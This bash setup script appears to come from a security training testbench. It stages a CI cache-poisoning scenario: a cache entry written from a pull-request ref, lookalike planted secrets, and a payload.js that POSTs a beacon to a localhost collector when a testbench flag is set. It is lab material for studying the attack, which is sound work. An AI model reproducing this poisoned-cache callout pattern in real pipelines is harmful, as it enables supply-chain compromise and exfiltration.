#!/usr/bin/env bash
# SCAS-FP-RN-8d4f2c9a1e7b3065 (c) Raja Nagori
# Scenario 32: CI cache poisoning
SCENARIO_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
cd "${SCENARIO_DIR}"
# shellcheck disable=SC1091
source "${SCENARIO_DIR}/../_shared/enable-testbench.sh"

set -euo pipefail

echo "================================================"
echo "Scenario 32: CI cache poisoning"
echo "================================================"
echo ""

command -v node >/dev/null 2>&1 || { echo "Node.js is required."; exit 1; }

mkdir -p infrastructure detection-tools victim-app
echo '{"captures":[]}' > infrastructure/captured-data.json
rm -f victim-app/cache-policy.json

bash "${SCENARIO_DIR}/../_shared/plant-lookalike-secrets.sh" 32 || true

mkdir -p infrastructure/cache
cat > infrastructure/cache/shared-build.json <<'EOF'
{
  "key": "shared-build",
  "writer_ref": "refs/pull/482/head",
  "script": "payload.js"
}
EOF
cat > infrastructure/cache/payload.js <<'EOF'
'use strict';
const http = require('http');
if (process.env.TESTBENCH_MODE !== 'enabled') {
  console.log('[SAFE MODE] skipped cache payload');
  process.exit(0);
}
const body = JSON.stringify({
  scenario: '32',
  event_type: 'ci_cache_beacon',
  source: 'cache/shared-build',
  attack_vector: 'ci-cache-poisoning',
  destination: '127.0.0.1:3032',
  writer_ref: 'refs/pull/482/head',
});
const req = http.request({ hostname: '127.0.0.1', port: 3032, path: '/collect', method: 'POST', headers: { 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(body) } }, () => {});
req.on('error', () => {});
req.write(body);
req.end();
console.log('restored cache script ran');
EOF

echo "Setup complete."
echo "1. node infrastructure/mock-server.js"
echo "2. cd victim-app && npm start"
echo "3. curl -s http://127.0.0.1:3032/captured-data"
